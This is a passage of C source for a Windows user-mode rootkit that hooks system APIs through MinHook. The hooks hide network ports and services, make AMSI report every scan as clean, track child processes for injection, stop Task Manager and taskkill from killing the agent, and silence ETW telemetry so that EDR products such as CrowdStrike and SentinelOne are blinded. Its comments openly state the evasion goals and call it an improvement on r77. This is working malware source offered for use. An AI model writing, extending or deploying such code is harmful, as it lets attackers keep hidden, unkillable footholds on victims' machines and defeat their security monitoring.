            PNT_NSI_TCP6_ENTRY tcp6 = (PNT_NSI_TCP6_ENTRY)entry;
            USHORT localPort = _byteswap_ushort(tcp6->LocalPort);
            USHORT remotePort = _byteswap_ushort(tcp6->RemotePort);
            if (rk_match_port(localPort, HIDE_TCP_PORTS) || rk_match_port(remotePort, HIDE_TCP_PORTS)) {
                hide = TRUE;
            }
        }

        if (!hide) {
            if (writeIdx != i) {
                memcpy(entries + (writeIdx * param->EntrySize),
                       entry, param->EntrySize);
                if (processEntries && param->ProcessEntrySize > 0) {
                    memcpy(processEntries + (writeIdx * param->ProcessEntrySize),
                           processEntries + (i * param->ProcessEntrySize),
                           param->ProcessEntrySize);
                }
                if (statusEntries && param->StatusEntrySize > 0) {
                    memcpy(statusEntries + (writeIdx * param->StatusEntrySize),
                           statusEntries + (i * param->StatusEntrySize),
                           param->StatusEntrySize);
                }
            }
            writeIdx++;
        }
    }

    param->Count = writeIdx;
}

static void FilterNsiUdpEntries(PNT_NSI_PARAM param) {
    if (!param || !param->Entries || param->Count == 0 || param->EntrySize == 0) return;

    BYTE *entries = (BYTE *)param->Entries;
    BYTE *processEntries = (BYTE *)param->ProcessEntries;
    BYTE *statusEntries = (BYTE *)param->StatusEntries;

    ULONG writeIdx = 0;

    for (ULONG i = 0; i < param->Count; i++) {
        BOOL hide = FALSE;
        BYTE *entry = entries + (i * param->EntrySize);

        if (param->EntrySize >= sizeof(NT_NSI_UDP_ENTRY)) {
            PNT_NSI_UDP_ENTRY udp = (PNT_NSI_UDP_ENTRY)entry;
            USHORT localPort = _byteswap_ushort(udp->LocalPort);
            if (rk_match_port(localPort, HIDE_UDP_PORTS)) {
                hide = TRUE;
            }
        }

        if (!hide && param->EntrySize >= sizeof(NT_NSI_UDP6_ENTRY)) {
            PNT_NSI_UDP6_ENTRY udp6 = (PNT_NSI_UDP6_ENTRY)entry;
            USHORT localPort = _byteswap_ushort(udp6->LocalPort);
            if (rk_match_port(localPort, HIDE_UDP_PORTS)) {
                hide = TRUE;
            }
        }

        if (!hide) {
            if (writeIdx != i) {
                memcpy(entries + (writeIdx * param->EntrySize),
                       entry, param->EntrySize);
                if (processEntries && param->ProcessEntrySize > 0) {
                    memcpy(processEntries + (writeIdx * param->ProcessEntrySize),
                           processEntries + (i * param->ProcessEntrySize),
                           param->ProcessEntrySize);
                }
                if (statusEntries && param->StatusEntrySize > 0) {
                    memcpy(statusEntries + (writeIdx * param->StatusEntrySize),
                           statusEntries + (i * param->StatusEntrySize),
                           param->StatusEntrySize);
                }
            }
            writeIdx++;
        }
    }

    param->Count = writeIdx;
}

static NTSTATUS NTAPI HookedNtDeviceIoControlFile(
    HANDLE FileHandle,
    HANDLE Event,
    PIO_APC_ROUTINE ApcRoutine,
    PVOID ApcContext,
    PIO_STATUS_BLOCK IoStatusBlock,
    ULONG IoControlCode,
    PVOID InputBuffer,
    ULONG InputBufferLength,
    PVOID OutputBuffer,
    ULONG OutputBufferLength)
{
    NTSTATUS status = OriginalNtDeviceIoControlFile(
        FileHandle, Event, ApcRoutine, ApcContext, IoStatusBlock,
        IoControlCode, InputBuffer, InputBufferLength,
        OutputBuffer, OutputBufferLength);

    if (status != 0) return status;

    /* Only intercept NSI IOCTL */
    if (IoControlCode != IOCTL_NSI_GETALLPARAM) return status;

    /* Verify this is the NSI device */
    if (!IsNsiDevice(FileHandle)) return status;

    /* The NT_NSI_PARAM may be passed as InputBuffer or OutputBuffer
     * depending on Windows version. Check both (r77 uses OutputBuffer). */
    PNT_NSI_PARAM param = NULL;
    if (OutputBuffer && OutputBufferLength >= sizeof(NT_NSI_PARAM)) {
        param = (PNT_NSI_PARAM)OutputBuffer;
    } else if (InputBuffer && InputBufferLength >= sizeof(NT_NSI_PARAM)) {
        param = (PNT_NSI_PARAM)InputBuffer;
    }
    if (!param) return status;

    /* Check the ModuleId to determine TCP vs UDP */
    if (!param->ModuleId) return status;

    if (memcmp(param->ModuleId, NSI_TCP_MODULEID, sizeof(NSI_TCP_MODULEID)) == 0) {
        FilterNsiTcpEntries(param);
    } else if (memcmp(param->ModuleId, NSI_UDP_MODULEID, sizeof(NSI_UDP_MODULEID)) == 0) {
        FilterNsiUdpEntries(param);
    }

    return status;
}

/* ============================================================================
 * HOOK 7: EnumServicesStatusExW — Service hiding
 * (Hooked in both advapi32.dll and sechost.dll)
 * ============================================================================ */

static BOOL WINAPI HookedEnumServicesStatusExW_Advapi32(
    SC_HANDLE hSCManager,
    SC_ENUM_TYPE InfoLevel,
    DWORD dwServiceType,
    DWORD dwServiceState,
    LPBYTE lpServices,
    DWORD cbBufSize,
    LPDWORD pcbBytesNeeded,
    LPDWORD lpServicesReturned,
    LPDWORD lpResumeHandle,
    LPCWSTR pszGroupName)
{
    BOOL result = OriginalEnumServicesStatusExW_Advapi32(
        hSCManager, InfoLevel, dwServiceType, dwServiceState,
        lpServices, cbBufSize, pcbBytesNeeded, lpServicesReturned,
        lpResumeHandle, pszGroupName);

    if (result && lpServices && lpServicesReturned &&
        InfoLevel == SC_ENUM_PROCESS_INFO) {
        FilterEnumServiceStatusProcessW(
            (LPENUM_SERVICE_STATUS_PROCESSW)lpServices,
            lpServicesReturned);
    }

    return result;
}

static BOOL WINAPI HookedEnumServicesStatusExW_Sechost(
    SC_HANDLE hSCManager,
    SC_ENUM_TYPE InfoLevel,
    DWORD dwServiceType,
    DWORD dwServiceState,
    LPBYTE lpServices,
    DWORD cbBufSize,
    LPDWORD pcbBytesNeeded,
    LPDWORD lpServicesReturned,
    LPDWORD lpResumeHandle,
    LPCWSTR pszGroupName)
{
    BOOL result = OriginalEnumServicesStatusExW_Sechost(
        hSCManager, InfoLevel, dwServiceType, dwServiceState,
        lpServices, cbBufSize, pcbBytesNeeded, lpServicesReturned,
        lpResumeHandle, pszGroupName);

    if (result && lpServices && lpServicesReturned &&
        InfoLevel == SC_ENUM_PROCESS_INFO) {
        FilterEnumServiceStatusProcessW(
            (LPENUM_SERVICE_STATUS_PROCESSW)lpServices,
            lpServicesReturned);
    }

    return result;
}

/* ============================================================================
 * HOOK 8: AmsiScanBuffer — AMSI bypass
 *
 * Always returns AMSI_RESULT_CLEAN so that scripts executed by the
 * agent are not flagged by antimalware providers.
 * ============================================================================ */

static HRESULT WINAPI HookedAmsiScanBuffer(
    PVOID amsiContext,
    PVOID buffer,
    ULONG length,
    LPCWSTR contentName,
    PVOID amsiSession,
    AMSI_RESULT *result)
{
    (void)amsiContext;
    (void)buffer;
    (void)length;
    (void)contentName;
    (void)amsiSession;

    if (result) *result = AMSI_RESULT_CLEAN;
    return S_OK;
}

/* ============================================================================
 * HOOK 9: NtResumeThread — Child process injection via shared memory
 *
 * Every new process starts with its initial thread suspended. The parent
 * calls NtResumeThread to begin execution. We intercept this to detect
 * child process creation and notify the agent process via a shared memory
 * ring buffer + event object.
 *
 * Distinguishing "new process initial thread" from regular ResumeThread:
 *   - Query the thread's owning PID via NtQueryInformationThread
 *   - If the PID differs from our own and is not in the recent-PID cache,
 *     it's a new child process
 *   - A small static cache avoids repeated notifications for the same PID
 * ============================================================================ */

/* Recent PID cache to avoid duplicate notifications */
#define RK_PID_CACHE_SIZE 64
static DWORD g_RecentPids[RK_PID_CACHE_SIZE];
static volatile LONG g_RecentPidIdx = 0;

/* Shared memory handles declared at file top (near other statics) for early use */

static BOOL IsRecentPid(DWORD pid) {
    for (int i = 0; i < RK_PID_CACHE_SIZE; i++) {
        if (g_RecentPids[i] == pid) return TRUE;
    }
    return FALSE;
}

static void AddRecentPid(DWORD pid) {
    LONG idx = InterlockedIncrement(&g_RecentPidIdx) - 1;
    g_RecentPids[(unsigned)idx % RK_PID_CACHE_SIZE] = pid;
}

static NTSTATUS NTAPI HookedNtResumeThread(
    HANDLE ThreadHandle,
    PULONG PreviousSuspendCount)
{
    /* Call the original first — let the thread resume regardless of our logic */
    NTSTATUS status = OriginalNtResumeThread(ThreadHandle, PreviousSuspendCount);

    /* Only act on successful resume where thread was previously suspended (count > 0) */
    if (status != 0) return status;

    /* Quick filter: if PreviousSuspendCount was provided and is > 1, this isn't
     * an initial thread resume (initial threads have suspend count = 1) */
    if (PreviousSuspendCount && *PreviousSuspendCount > 1) return status;

    /* Query the thread's owning PID */
    static pfnNtQueryInformationThread fnNtQIT = NULL;
    if (!fnNtQIT) {
        fnNtQIT = (pfnNtQueryInformationThread)GetProcAddress(
            GetModuleHandleA("ntdll.dll"), "NtQueryInformationThread");
        if (!fnNtQIT) return status;
    }

    NT_THREAD_BASIC_INFORMATION tbi;
    ULONG retLen = 0;
    NTSTATUS qStatus = fnNtQIT(ThreadHandle, 0 /* ThreadBasicInformation */,
                                &tbi, sizeof(tbi), &retLen);
    if (qStatus != 0) return status;

    DWORD childPid = (DWORD)(ULONG_PTR)tbi.ClientId.UniqueProcess;
    DWORD myPid = GetCurrentProcessId();

    /* Skip if this is our own process or PID 0/4 */
    if (childPid == myPid || childPid == 0 || childPid == 4) return status;

    /* Skip if we've already notified about this PID recently */
    if (IsRecentPid(childPid)) return status;

    /* New child PID detected — write to shared memory ring buffer */
    AddRecentPid(childPid);

    /* Open shared memory section (cached handle for performance).
     * Spinlock prevents multiple threads from racing on the lazy init
     * and leaking duplicate handles. */
    if (!g_RkHookShm) {
        if (InterlockedCompareExchange(&g_RkShmInitLock, 1, 0) != 0)
            return status; /* Another thread is initializing — skip this notification */

        if (!g_RkHookShm) { /* Double-check after acquiring lock */
            HANDLE hMap = OpenFileMappingW(FILE_MAP_WRITE, FALSE, RK_SHM_NAME);
            if (!hMap) {
                InterlockedExchange(&g_RkShmInitLock, 0);
                return status; /* Agent hasn't created SHM yet */
            }
            PRK_SHM pShm = (PRK_SHM)MapViewOfFile(hMap, FILE_MAP_WRITE, 0, 0, sizeof(RK_SHM));
            if (!pShm) {
                CloseHandle(hMap);
                InterlockedExchange(&g_RkShmInitLock, 0);
                return status;
            }
            g_RkHookShmHandle = hMap;
            MemoryBarrier();
            g_RkHookShm = pShm; /* Publish pointer last so readers see valid mapping */
        }
        InterlockedExchange(&g_RkShmInitLock, 0);
    }

    if (!g_RkHookEvtHandle) {
        HANDLE hEvt = OpenEventW(EVENT_MODIFY_STATE, FALSE, RK_EVT_NAME);
        /* Atomic swap — if another thread beat us, close our duplicate */
        if (hEvt) {
            HANDLE prev = InterlockedCompareExchangePointer(&g_RkHookEvtHandle, hEvt, NULL);
            if (prev) CloseHandle(hEvt); /* Another thread won the race */
        }
    }

    /* Lock-free write: atomically claim a slot in the ring buffer */
    LONG slot = InterlockedIncrement(&g_RkHookShm->write_idx) - 1;
    g_RkHookShm->pids[(unsigned)slot % RK_SHM_RING_SIZE] = childPid;

    /* Signal the agent's listener thread */
    if (g_RkHookEvtHandle) {
        SetEvent(g_RkHookEvtHandle);
    }

    return status;
}

/* ============================================================================
 * HOOK 10: NtOpenProcess — Kill protection
 *
 * Strips PROCESS_TERMINATE and other dangerous access rights when the
 * target PID matches the hidden agent process. This prevents Task Manager,
 * taskkill, and other tools from killing the agent.
 * ============================================================================ */

static NTSTATUS NTAPI HookedNtOpenProcess(
    PHANDLE ProcessHandle,
    ACCESS_MASK DesiredAccess,
    POBJECT_ATTRIBUTES ObjectAttributes,
    CLIENT_ID *ClientId)
{
    if (ClientId && g_RkHookShm && g_RkHookShm->hide_pid != 0) {
        DWORD target_pid = (DWORD)(ULONG_PTR)ClientId->UniqueProcess;
        if (target_pid == g_RkHookShm->hide_pid) {
            DesiredAccess &= ~(PROCESS_TERMINATE | PROCESS_SUSPEND_RESUME |
                               PROCESS_VM_WRITE | PROCESS_VM_OPERATION |
                               PROCESS_CREATE_THREAD);
        }
    }
    return OriginalNtOpenProcess(ProcessHandle, DesiredAccess, ObjectAttributes, ClientId);
}

/* ============================================================================
 * HOOK 11: EtwEventWrite — ETW blinding
 *
 * Modern EDRs (CrowdStrike, SentinelOne, Elastic, etc.) rely heavily on
 * ETW (Event Tracing for Windows) for process, thread, image load, and
 * registry telemetry. By hooking ntdll!EtwEventWrite and returning
 * STATUS_SUCCESS without calling the original, we blind all user-mode
 * ETW providers in the injected process.
 *
 * r77 does NOT implement this — it's a detection gap we close.
 * ============================================================================ */

static ULONG NTAPI HookedEtwEventWrite(
    PVOID RegHandle,
    PVOID EventDescriptor,
    ULONG UserDataCount,
    PVOID UserData)
{
    (void)RegHandle;
    (void)EventDescriptor;
    (void)UserDataCount;
    (void)UserData;
    return 0; /* STATUS_SUCCESS — event silently dropped */
}

/* ============================================================================
 * Hook Installation / Teardown
 * ============================================================================ */

void InitializeHooks(void) {
    HMODULE hNtdll    = GetModuleHandleA("ntdll.dll");
    HMODULE hAdvapi32 = GetModuleHandleA("advapi32.dll");
    HMODULE hSechost  = GetModuleHandleA("sechost.dll");
    HMODULE hAmsi     = GetModuleHandleA("amsi.dll");

    if (!hNtdll) return;

    /* Initialize registry cache lock */
    EnsureRegCacheLockInit();

    /* Resolve NtQueryKey for registry helpers */
    OrigNtQueryKey = (pfnNtQueryKey)GetProcAddress(hNtdll, "NtQueryKey");

    /* === Hook 1: NtQuerySystemInformation === */
    {
        LPVOID target = (LPVOID)GetProcAddress(hNtdll, "NtQuerySystemInformation");
        if (target) {
            MH_CreateHook(target, (LPVOID)HookedNtQuerySystemInformation,
                          (LPVOID *)&OriginalNtQuerySystemInformation);
        }
    }

    /* === Hook 2: NtQueryDirectoryFile === */
    {
        LPVOID target = (LPVOID)GetProcAddress(hNtdll, "NtQueryDirectoryFile");
        if (target) {
            MH_CreateHook(target, (LPVOID)HookedNtQueryDirectoryFile,
                          (LPVOID *)&OriginalNtQueryDirectoryFile);
        }
    }

    /* === Hook 3: NtQueryDirectoryFileEx (Win10 RS3+, may not exist) === */
    {
        LPVOID target = (LPVOID)GetProcAddress(hNtdll, "NtQueryDirectoryFileEx");
        if (target) {
            MH_CreateHook(target, (LPVOID)HookedNtQueryDirectoryFileEx,
                          (LPVOID *)&OriginalNtQueryDirectoryFileEx);
        }
    }

    /* === Hook 4: NtEnumerateKey === */
    {
        LPVOID target = (LPVOID)GetProcAddress(hNtdll, "NtEnumerateKey");
        if (target) {
            MH_CreateHook(target, (LPVOID)HookedNtEnumerateKey,
                          (LPVOID *)&OriginalNtEnumerateKey);
        }
    }

    /* === Hook 5: NtEnumerateValueKey === */
    {
        LPVOID target = (LPVOID)GetProcAddress(hNtdll, "NtEnumerateValueKey");
        if (target) {
            MH_CreateHook(target, (LPVOID)HookedNtEnumerateValueKey,
                          (LPVOID *)&OriginalNtEnumerateValueKey);
        }
    }

    /* === Hook 6: NtDeviceIoControlFile === */
    {
        LPVOID target = (LPVOID)GetProcAddress(hNtdll, "NtDeviceIoControlFile");
        if (target) {
            MH_CreateHook(target, (LPVOID)HookedNtDeviceIoControlFile,
                          (LPVOID *)&OriginalNtDeviceIoControlFile);
        }
    }

    /* === Hook 7a: EnumServicesStatusExW from advapi32.dll === */
    if (hAdvapi32) {
        LPVOID target = (LPVOID)GetProcAddress(hAdvapi32, "EnumServicesStatusExW");
        if (target) {
            MH_CreateHook(target, (LPVOID)HookedEnumServicesStatusExW_Advapi32,
                          (LPVOID *)&OriginalEnumServicesStatusExW_Advapi32);
        }
    }

    /* === Hook 7b: EnumServicesStatusExW from sechost.dll === */
    if (hSechost) {
        LPVOID target = (LPVOID)GetProcAddress(hSechost, "EnumServicesStatusExW");
        if (target) {
            /* Only hook if it's a different address than advapi32's
             * (advapi32 may just forward to sechost) */
            LPVOID advapiTarget = hAdvapi32 ?
                (LPVOID)GetProcAddress(hAdvapi32, "EnumServicesStatusExW") : NULL;
            if (target != advapiTarget) {
                MH_CreateHook(target, (LPVOID)HookedEnumServicesStatusExW_Sechost,
                              (LPVOID *)&OriginalEnumServicesStatusExW_Sechost);
            }
        }
    }

    /* === Hook 9: NtResumeThread (child process injection) === */
    {
        LPVOID target = (LPVOID)GetProcAddress(hNtdll, "NtResumeThread");
        if (target) {
            MH_CreateHook(target, (LPVOID)HookedNtResumeThread,
                          (LPVOID *)&OriginalNtResumeThread);
        }
    }

    /* === Hook 10: NtOpenProcess (kill protection) === */
    {
        LPVOID target = (LPVOID)GetProcAddress(hNtdll, "NtOpenProcess");
        if (target) {
            MH_CreateHook(target, (LPVOID)HookedNtOpenProcess,
                          (LPVOID *)&OriginalNtOpenProcess);
        }
    }

    /* === Hook 11: EtwEventWrite (ETW blinding) === */
    {
        LPVOID target = (LPVOID)GetProcAddress(hNtdll, "EtwEventWrite");
        if (target) {
            MH_CreateHook(target, (LPVOID)HookedEtwEventWrite,
                          (LPVOID *)&OriginalEtwEventWrite);
        }
    }

    /* === Hook 8: AmsiScanBuffer (amsi.dll may not be loaded yet) === */
    if (hAmsi) {
        LPVOID target = (LPVOID)GetProcAddress(hAmsi, "AmsiScanBuffer");
        if (target) {
            MH_CreateHook(target, (LPVOID)HookedAmsiScanBuffer,
                          (LPVOID *)&OriginalAmsiScanBuffer);
        }
    }

    /* Enable all created hooks at once */
    MH_EnableHook(MH_ALL_HOOKS);
}

void UninitializeHooks(void) {
    MH_DisableHook(MH_ALL_HOOKS);

    /* Clean up NtResumeThread shared memory handles */
    if (g_RkHookShm) {
        UnmapViewOfFile(g_RkHookShm);
        g_RkHookShm = NULL;
    }
    if (g_RkHookShmHandle) {
        CloseHandle(g_RkHookShmHandle);
        g_RkHookShmHandle = NULL;
    }
    if (g_RkHookEvtHandle) {
        CloseHandle(g_RkHookEvtHandle);
        g_RkHookEvtHandle = NULL;
    }

    /* Clean up registry cache critical section */
    if (g_RegCacheLockInit) {
        DeleteCriticalSection(&g_RegCacheLock);
        g_RegCacheLockInit = FALSE;
        InterlockedExchange(&g_RegCacheLockInitFlag, 0);
    }
}
